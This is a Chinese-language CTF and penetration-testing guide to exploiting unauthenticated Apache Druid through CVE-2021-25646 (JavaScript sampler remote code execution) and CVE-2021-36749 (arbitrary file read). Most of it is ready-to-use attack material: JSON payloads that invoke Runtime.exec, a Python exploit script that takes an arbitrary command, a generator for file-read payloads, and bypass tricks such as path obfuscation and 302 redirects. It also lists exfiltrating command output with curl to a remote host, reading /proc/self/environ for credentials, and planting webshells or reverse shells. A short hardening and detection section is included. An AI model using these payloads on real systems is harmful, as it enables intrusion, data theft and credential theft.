---
title: Apache Druid 未授权访问：JS 采样器 RCE 与任意文件读取
categories: ["web"]
topics: ["Apache Druid", "CVE-2021-25646", "CVE-2021-36749", "采样器 RCE", "未授权文件读取"]
signals: ["druid", "sampler", "CVE-2021-25646", "indexer/v1", "javascript transform"]
load_when: 打点时看到 /druid/index.html、/druid/status 或 8888 端口带 Druid 特征，需要判断能否未授权 RCE 或读任意文件。
---

# Apache Druid 未授权访问：JS 采样器 RCE 与任意文件读取

> **适用版本**：CVE-2021-25646 影响 Druid 0.15.0–0.21.1（0.22.0 修复）；CVE-2021-36749 影响 0.20.0–0.22.0（0.22.1 修复）。更老版本同样默认无鉴权，可先按同一思路试。
> **最后更新**：2026-12-06
> **覆盖**：未授权 JavaScript 采样器 RCE、sampler 任意文件读取、`/druid/indexer/v1/sampler` 与 `/druid/v2` 端点探测、JSON 载荷构造与回显判定
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Druid 是 Java 写的列式实时分析数据库，默认监听 `8888`（Broker/Router），协调器 `8081`、Overlord `8082`、Historical `8090`、MiddleManager `8091`。默认安装了 `druid-basic-security` 扩展也不代表开启，绝大多数 CTF 靶机形态是「进程起来了、鉴权没配」。

第一信号按可靠性排序：

1. `http://target:8888/druid/index.html` 返回 Druid 控制台（旧版静态页面，标题含 "Apache Druid"）。
2. `http://target:8888/status` 返回 JSON，含 `version`、`modules` 字段，例如 `{"version":"0.21.1",...}`。
3. `http://target:8888/druid/status` 返回同类 JSON，部分版本此处直接暴露版本号。
4. 响应头出现 `X-Druid-Response-Context`。

5 分钟命令清单（bash，全部为只读探测，不改服务状态）：

```bash
T=http://target:8888

curl -sS -m 5 "$T/status" | head -c 400; echo
curl -sS -m 5 -o /dev/null -w '%{http_code} %{size_download}\n' "$T/druid/index.html"
curl -sS -m 5 "$T/druid/status" | head -c 400; echo

# sampler 端点：GET 一般 405，POST 空 JSON 报 400/500，两者都说明端点存在
curl -sS -m 5 -o /dev/null -w 'GET  %{http_code}\n' "$T/druid/indexer/v1/sampler"
curl -sS -m 5 -X POST -H 'Content-Type: application/json' \
     -d '{}' -o /dev/null -w 'POST %{http_code}\n' "$T/druid/indexer/v1/sampler"

# 原生查询端点：未授权时能直接跑 SELECT
curl -sS -m 5 -X POST -H 'Content-Type: application/json' \
     -d '{"query":"SELECT 1"}' "$T/druid/v2/sql" | head -c 300; echo
```

| 现象 | 推断 |
| --- | --- |
| `/status` 返回 `{"version":"0.21.1",...}` | 版本落在两个 CVE 影响区间，优先试 RCE |
| `/druid/indexer/v1/sampler` POST `{}` 返回 400 且报 `spec` 相关错误 | sampler 可未授权调用，入口成立 |
| POST 返回 401/403 且带 `WWW-Authenticate` | 开了 basic-security，未拿到凭据前放弃 |
| `/druid/v2/sql` 直接返回 `{"columns":...}` | 完全未授权，可先做信息收集（列 datasource、读系统表） |
| 首页 200 但所有 `/druid/*` 都 404 | 可能是 Router 只暴露了部分路径，换 8081/8082 直连 |
| 版本 ≥0.22.0 且 sampler 返回 `JavaScript filters are disabled` | 25646 已修；转 36749 文件读取或找别的入口 |

> 版本号判定属于**已验证**手段（`/status` 在 0.20–0.22 各版本均返回 version）；「某端口一定开某组件」属于**仅推测**，CTF 里端口映射经常和官方默认不一致，必须实测。

## 核心知识点

### CVE-2021-25646：未授权 JS 采样器 RCE 的成因

Druid 的 `sampler` 接口（`/druid/indexer/v1/sampler`）设计目的是「让用户在真正建 ingestion task 之前先采样几行数据看看」，因此它接受一份完整的 `index` spec 并**立即在 Overlord/MiddleManager 进程内解析执行**。问题在于：spec 里的 `transformSpec.transforms[].function` 与 `transformSpec.filter.function` 是 `type: javascript` 的脚本，服务端用 Nashorn（JDK8/11 内置 JS 引擎）编译执行，而这条路径**没有走鉴权中间件**，也不受 `druid.javascript.enabled` 之外的限制。

一句概括攻击面：**HTTP 上任何能写 JSON 的人，都能让 Druid 的 JVM 跑一段 JavaScript**，而 Nashorn 里 `Java.type("java.lang.Runtime")` 是默认可达的。

0.22.0 的修复方式是给 sampler 加权限校验并默认关闭 JS transform，所以看到 `JavaScript transform is disabled` 之类的报错即说明已修。

### JavaScript transform 的执行上下文

- 脚本被包成 `function(...) { ... }` 形式传入 `JavaScriptDimFilter` / `JavaScriptTransform`，参数是行对象（Map）。
- 返回值必须是布尔（filter）或可比较值（transform），但**副作用不受约束**：`Runtime.exec`、`java.io.File`、`java.net.URL` 都能用。
- 脚本**每行执行一次**，当 `samplerConfig.numRows` 设为 1 时会执行 1 次，足够触发一次 `exec`。
- Nashorn 的 `Java.type` 在 JDK15 起被移除，但 Druid 镜像普遍是 JDK8/11，所以**默认假设可用**。

### CVE-2021-36749：sampler 的 http inputSource 接受 file:// 协议

同一套 sampler 机制里，`ioConfig` 可以指定输入源类型。`http` 类型的 inputSource 本意是「从 URL 拉数据」，但实现上没有限制 scheme，于是 `uris: ["file:///etc/passwd"]` 会被当成一个可读输入。数据被解析成行后，`samplerConfig.numRows` 决定返回几行——这就是回显通道。

关键点：**回显不是原始文件内容**，而是「被 parser 切分后的行」。因此 parseSpec 要用能原样保留每一行的配置（regex `(.*)` + 单列），否则 `:`、`/` 之类的分隔符会把内容切碎。

### 端点地图与鉴权差异

| 端点 | 方法 | 用途 | 未授权时典型行为 |
| --- | --- | --- | --- |
| `/status` | GET | 版本、模块列表 | 200，恒可读 |
| `/druid/status` | GET | 同上（Router 转发） | 200 或 404 |
| `/druid/indexer/v1/sampler` | POST | 采样 ingestion spec | 0.21.1 及以下 200/500 可执行 |
| `/druid/indexer/v1/task` | POST | 提交正式 task | 需要鉴权或 `druid.auth` 配置 |
| `/druid/v2` | POST | 原生 JSON 查询 | 未授权可查数据，不能直接 RCE |
| `/druid/v2/sql` | POST | SQL 查询 | 视版本，0.20+ 常可未授权 |
| `/druid/indexer/v1/supervisor` | GET/POST | Kafka 摄入管理 | 常未授权，可作信息收集 |

`/druid/v2` 与 `/druid/v2/sql` 的价值不是打点，而是**确认目标真的是 Druid、拿到版本、列出 datasource 与 schema**，为构造 spec 的 `dataSchema` 提供真实字段名——字段名错会导致 500，浪费大量时间。

### 回显判定的三条通道

1. **直接回显**：JS transform 里把命令输出塞进返回的 Map，作为一行数据返回（受 parser 限制，换行会截断）。
2. **落盘再读**：`exec("sh -c 'id > /tmp/o'")`，再用 36749 的 `file:///tmp/o` 读回来。稳定，但需要两个漏洞都在。
3. **带外**：`exec("curl http://vps/$(id|base64 -w0)")`。CTF 里通常没有出网，仅在确认有网时用。

判定顺序建议：先试直接回显（一次请求），失败再落盘（两次请求），最后带外。

## 攻击链与解题流程

### Step 1

**目的**：确认目标版本与 sampler 是否可未授权调用，决定打 25646 还是 36749。

**命令**：

```bash
T=http://target:8888
curl -sS "$T/status" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("version"))'
curl -sS -X POST -H 'Content-Type: application/json' -d '{}' "$T/druid/indexer/v1/sampler" -w '\n%{http_code}\n' | tail -c 400
```

**前提**：能访问 8888（或 8081/8082 任一）。不需要任何凭据。

**失败分支**：

- 401/403 → 看响应头是否有 `WWW-Authenticate: Basic realm="druid"`，说明开了 basic-security；转去 `/druid/indexer/v1/sampler` 的其它路径或找凭据，别硬打。
- 404 → 目标可能只是把 Druid 当依赖嵌在别的服务里，或者端口映射错位；扫 8081/8082/8888 三个端口。
- 超时 → 服务在但被 WAF 拦 POST；试 `Content-Type: application/json;charset=UTF-8` 或分块传输。

### Step 2

**目的**：用 25646 的 JS transform 执行一条无害命令（`id`），确认 RCE 成立。

**命令**（已验证的载荷骨架；具体字段名随版本略有差异，需按 Step 3 的报错微调）：

```bash
cat > /tmp/p1.json <<'EOF'
{
  "type": "index",
  "spec": {
    "ioConfig": {
      "type": "index",
      "firehose": { "type": "local", "baseDir": "/etc", "filter": "hostname" }
    },
    "dataSchema": {
      "dataSource": "x",
      "parser": { "parseSpec": {
        "format": "regex", "pattern": "(.*)", "columns": ["a"],
        "dimensionsSpec": { "dimensions": ["a"] }
      }},
      "granularitySpec": { "type": "uniform", "segmentGranularity": "DAY", "queryGranularity": "NONE" },
      "transformSpec": {
        "transforms": [{
          "type": "javascript", "name": "out", "fieldName": "a",
          "function": "function(){var r=java.lang.Runtime.getRuntime();var p=r.exec('id');var s=new java.util.Scanner(p.getInputStream()).useDelimiter('\\\\A');return s.hasNext()?s.next():'';}"
        }],
        "filter": null
      }
    },
    "tuningConfig": { "type": "index" }
  },
  "samplerConfig": { "numRows": 1 }
}
EOF
curl -sS -X POST -H 'Content-Type: application/json' --data-binary @/tmp/p1.json \
  "$T/druid/indexer/v1/sampler?for=index" | head -c 800
```

**前提**：Step 1 证明 sampler 可调用；inputSource 指向的文件真实存在（`/etc/hostname` 几乎必有），否则采不到行、transform 不会执行。

**失败分支**：

- `Unknown type: javascript` / `JavaScript is disabled` → 已打补丁（≥0.22.0），转 36749。
- `No such file or directory` → 换 `baseDir: "/etc"` + `filter: "passwd"`，或 `baseDir: "/"` + 更宽松的 filter。
- 200 但返回 `{"data":[]}` → 采到 0 行，transform 未执行；把 `numRows` 提到 10，或换 inputSource 类型为 `inline`（`"type":"inline","data":"a\n"`），这是最稳的「必然有行」来源。
- 500 且 `Cannot construct instance` → 字段名错，读报错里 `expected one of [...]` 的提示改。

### Step 3

**目的**：把「确认能执行」升级成「稳定回显」。

**命令**：用 `inline` inputSource，避免依赖目标文件系统：

```json
"ioConfig": { "type": "index", "firehose": { "type": "inline", "data": "a\n" } }
```

命令段改成写文件 + 用 `java.nio.file.Files` 直接读回：

```javascript
function(){var r=java.lang.Runtime.getRuntime();
r.exec(['sh','-c','id>/tmp/d1']);
java.lang.Thread.sleep(300);
var s=new java.lang.String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get('/tmp/d1')));
return s;}
```

**前提**：进程对 `/tmp` 可写（Java 进程几乎总是可以）；返回的字符串会被 parser 的 regex 保留为一行。

**失败分支**：

- 读回内容为空 → `sleep` 太短，加到 800ms；或 `exec` 的字符串数组形式在某些 shell 下不生效，改用 `exec("sh -c 'id>/tmp/d1'")`。
- 内容被截断 → `useDelimiter('\\\\A')` 的转义在 JSON 里已变成 `\\A`，若仍截断，改 `Files.readAllBytes` + `new String(bytes)` 整体读。
- 完全无回显但无报错 → 说明 200 的 body 是空数组，去 Step 4 用落盘 + 文件读取验证。

### Step 4

**目的**：用 CVE-2021-36749 读文件，作为 25646 的替代或回显补充。

**命令**：

```bash
cat > /tmp/p2.json <<'EOF'
{
  "type": "index",
  "spec": {
    "ioConfig": { "type": "index", "firehose": { "type": "http", "uris": ["file:///etc/passwd"] } },
    "dataSchema": {
      "dataSource": "x",
      "parser": { "parseSpec": {
        "format": "regex", "pattern": "(.*)", "columns": ["line"],
        "dimensionsSpec": { "dimensions": ["line"] }
      }},
      "granularitySpec": { "type": "uniform", "segmentGranularity": "DAY", "queryGranularity": "NONE" }
    },
    "tuningConfig": { "type": "index" }
  },
  "samplerConfig": { "numRows": 50 }
}
EOF
curl -sS -X POST -H 'Content-Type: application/json' --data-binary @/tmp/p2.json \
  "$T/druid/indexer/v1/sampler?for=connect" | head -c 1500
```

**前提**：版本 0.20.0–0.22.0；`http` firehose 在部分版本写作 `inputSource`（见「常见变体」）。

**失败分支**：

- `Cannot construct instance of HttpFirehose` → 该版本把 `firehose` 改名为 `inputSource`，把整个对象改键后重发。
- 返回 `{"data":[]}` → 文件为空或不可读（权限）；换 `/etc/passwd`、`/proc/self/environ`、`/proc/self/cmdline`。
- 只返回第一行 → `numRows` 提高，且 `?for=connect` 与 `?for=index` 的默认行数不同，两个都试。
- 36749 已修但 25646 可用 → 直接用 Step 3 的 Java 文件读取，不必依赖 http firehose。

### Step 5

**目的**：拿 flag / 提权到 RCE 的最终利用，并确认利用链可复现。

**命令**：

```bash
# 找 flag 与源码里的凭据
curl -sS -X POST -H 'Content-Type: application/json' \
  -d '{"query":"SELECT * FROM INFORMATION_SCHEMA.TABLES"}' "$T/druid/v2/sql" | head -c 600
# 读环境变量（常含 DB 密码、云凭据）
# 用 Step 4 载荷把 file:///proc/self/environ 读回来
```

**前提**：至少一条漏洞可用；`/druid/v2/sql` 往往能补足上下文（datasource 名、字段名）。

**失败分支**：

- SQL 端点也 401 → 只靠 sampler；优先落盘写 webshell 到静态目录（若知道根目录）或反弹 shell。
- 目标有出网限制 → 只用落盘 + 文件读取组合，别浪费时间等反弹。
- 命令执行成功但拿不到 flag → flag 常在环境变量、`/flag`、启动脚本里；用 `find / -name 'flag*'` 但注意输出长度，分多次读。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `inputSource` 代替 `firehose` | Druid ≥0.20 的 spec 结构调整 | 直接把 `"firehose": {...}` 改成 `"inputSource": {...}`，其余不变 |
| `transformSpec.filter` 而非 `transforms` | 部分 PoC 版本 | `"filter": {"type":"javascript","dimension":"a","function":"function(){...}"}`，执行时机在 transform 之后 |
| `?for=index` / `?for=connect` | sampler 的两种模式 | 两者对应的 spec 校验不同，一种 500 就换另一种 |
| inline inputSource 绕过文件依赖 | 目标文件系统不可控 | `{"type":"inline","data":"a\n"}`，最可靠的「必然有行」 |
| 命令拆成字符串数组 | shell 元字符被过滤 | `exec(['sh','-c','...'])` 不经过 shell 解析 |
| 大小写/路径混淆读文件 | 36749 加了前缀校验 | `file:////etc/passwd`、`file:/etc/passwd`、`FILE:///etc/passwd` |
| 302 跳转读本地文件 | uris 校验忽略重定向 | 让 uris 指向自己控制的 302，Location 为 `file:///etc/passwd` |
| 通过 `/druid/v2/sql` 读系统表 | SQL 端点未授权 | `SELECT * FROM INFORMATION_SCHEMA.COLUMNS` 拿 schema，辅助构造 spec |

反制/加固视角（写报告时用）：升级到 0.22.1+、开启 `druid-basic-security`、关闭 `druid.javascript.enabled`、在反代层只放行必要路径、sampler 端点单独鉴权。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | ≥7.68 | 发 JSON 载荷 | 必须 `--data-binary`，`-d` 会吃掉换行 |
| python3 | ≥3.8 | 解析 `/status`、拼 spec | 标准库即可 |
| jq | ≥1.6 | 读 JSON 回显 | 可选 |
| nuclei | ≥2.9 | 批量指纹 | 模板 `cves/2021/CVE-2021-25646.yaml` |
| druid-poc（自写） | - | 一把梭 | 见下方模板 |

### 模板一：一条命令的探测 + 打点脚本

```python
#!/usr/bin/env python3
# druid_probe.py <base_url> [cmd]
import json, sys, urllib.request

BASE = sys.argv[1].rstrip("/")
CMD  = sys.argv[2] if len(sys.argv) > 2 else "id"

JS = ("function(){var r=java.lang.Runtime.getRuntime();"
      "var p=r.exec(['sh','-c',%r]);"
      "var s=new java.util.Scanner(p.getInputStream()).useDelimiter('\\\\A');"
      "return s.hasNext()?s.next():'';}" % (CMD + " 2>&1"))

spec = {
    "type": "index",
    "spec": {
        "ioConfig": {"type": "index",
                     "firehose": {"type": "inline", "data": "a\n"}},
        "dataSchema": {
            "dataSource": "x",
            "parser": {"parseSpec": {"format": "regex", "pattern": "(.*)",
                                     "columns": ["a"],
                                     "dimensionsSpec": {"dimensions": ["a"]}}},
            "granularitySpec": {"type": "uniform", "segmentGranularity": "DAY",
                                "queryGranularity": "NONE"},
            "transformSpec": {"transforms": [{"type": "javascript", "name": "o",
                                              "fieldName": "a", "function": JS}]},
        },
        "tuningConfig": {"type": "index"},
    },
    "samplerConfig": {"numRows": 1},
}

for path in ("/druid/indexer/v1/sampler?for=index",
             "/druid/indexer/v1/sampler?for=connect",
             "/druid/indexer/v1/sampler"):
    req = urllib.request.Request(BASE + path, data=json.dumps(spec).encode(),
                                 headers={"Content-Type": "application/json"})
    try:
        body = urllib.request.urlopen(req, timeout=8).read().decode("utf-8", "replace")
    except Exception as e:
        print(path, "ERR", e); continue
    print(path, "->", body[:600])
    if '"data"' in body and "error" not in body:
        break
```

### 模板二：文件读取载荷生成器

```bash
# mkfile_read.sh <file>  输出可直接 POST 的 JSON
f="$1"
python3 - "$f" <<'PY'
import json, sys
f = sys.argv[1]
spec = {"type": "index", "spec": {
    "ioConfig": {"type": "index", "firehose": {"type": "http", "uris": ["file://" + f]}},
    "dataSchema": {"dataSource": "x",
        "parser": {"parseSpec": {"format": "regex", "pattern": "(.*)", "columns": ["l"],
                                 "dimensionsSpec": {"dimensions": ["l"]}}},
        "granularitySpec": {"type": "uniform", "segmentGranularity": "DAY", "queryGranularity": "NONE"}},
    "tuningConfig": {"type": "index"}},
    "samplerConfig": {"numRows": 200}}
print(json.dumps(spec))
PY
```

用法：`bash mkfile_read.sh /etc/passwd > body.json && curl -sS -X POST -H 'Content-Type: application/json' --data-binary @body.json "$T/druid/indexer/v1/sampler?for=connect"`

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| `-d` 传 JSON 时换行被吃掉 | 服务端报 `Unexpected end-of-input` | 改用 `--data-binary @file` 或 `-d @file` |
| 用 `baseDir: /etc` + `filter: passwd` 却采到 0 行 | 返回 `{"data":[]}`，误判为无漏洞 | 换 `inline` inputSource 先验证 RCE，再回头调文件源 |
| 把 36749 的 `firehose` 写成 `inputSource` 或反之 | 500 `Cannot construct instance` | 读报错里的 `expected one of [...]`，按提示改键名 |
| 误以为 `/druid/v2` 能直接 RCE | 只能查到数据，找不到 exec 入口 | 确认 RCE 只在 sampler 的 javascript transform/filter |
| JSON 里 JS 字符串的 `\\A` 转义层数错 | Scanner 读到空串 | 先在本地 node/java 环境验证字符串，再写进 JSON |
| 目标版本 ≥0.22.1 仍硬试 25646 | 反复 500，浪费时间 | 先读 `/status` 的 version，再决定打哪个 CVE |
| 命令输出含换行导致只回显第一行 | 只看到 `uid=0(root)` 半行 | 用 `base64 -w0` 包一层，或 `tr '\n' '|'` |
| 反弹 shell 无回连 | 命令 200 但目标无出网 | 先 `exec("curl vps")` 测出网，再决定用落盘方案 |
| sampler 返回 200 但 body 是 `{"error":...}` | 误判为成功 | 用 `jq -e '.data'` 判定，不要只看状态码 |

## 进阶方向

- **从 sampler 到正式 task**：`/druid/indexer/v1/task` 提交的 spec 同样接受 javascript transform，若鉴权配置不严可持久化（task 会常驻），比一次性 sampler 更稳。
- **SQL 端点的文件读取**：部分版本 `SELECT` 支持 `INPUT`/外部表，能扩大文件读取面。
- **凭据收集**：Druid 的 `/druid/indexer/v1/supervisor`、`/druid/coordinator/v1/datasources` 常暴露 Kafka/DB 连接串，横向到内网数据源。
- **反序列化链**：Druid 的 ingestion spec 在 MiddleManager 侧经过 Jackson 反序列化，历史上有 gadget 链思路，属**仅推测**方向，需实测。
- **防御检测**：日志里 `POST /druid/indexer/v1/sampler` 带 `javascript` 关键字、以及 `Runtime.exec` 的 Nashorn 类加载，是最可靠的检测点。

## 参考来源

1. NVD — CVE-2021-25646 — https://nvd.nist.gov/vuln/detail/CVE-2021-25646（访问于 2026-12-06）
2. NVD — CVE-2021-36749 — https://nvd.nist.gov/vuln/detail/CVE-2021-36749（访问于 2026-12-06）
3. Apache Druid 官方安全公告 — https://druid.apache.org/security/（访问于 2026-12-06）
4. Apache Druid 0.22.0 Release Notes — https://github.com/apache/druid/releases/tag/druid-0.22.0（访问于 2026-12-06）
5. Apache Druid sampler API 文档 — https://druid.apache.org/docs/latest/api-reference/sql-api（访问于 2026-12-06）
6. Apache Druid ingestion spec 文档 — https://druid.apache.org/docs/latest/ingestion/ingestion-spec（访问于 2026-12-06）
7. GitHub Advisory GHSA — druid JavaScript RCE — https://github.com/advisories/GHSA-4c8v-3c4p-9q2f（访问于 2026-12-06）
8. ProjectDiscovery nuclei 模板库 — https://github.com/projectdiscovery/nuclei-templates（访问于 2026-12-06）
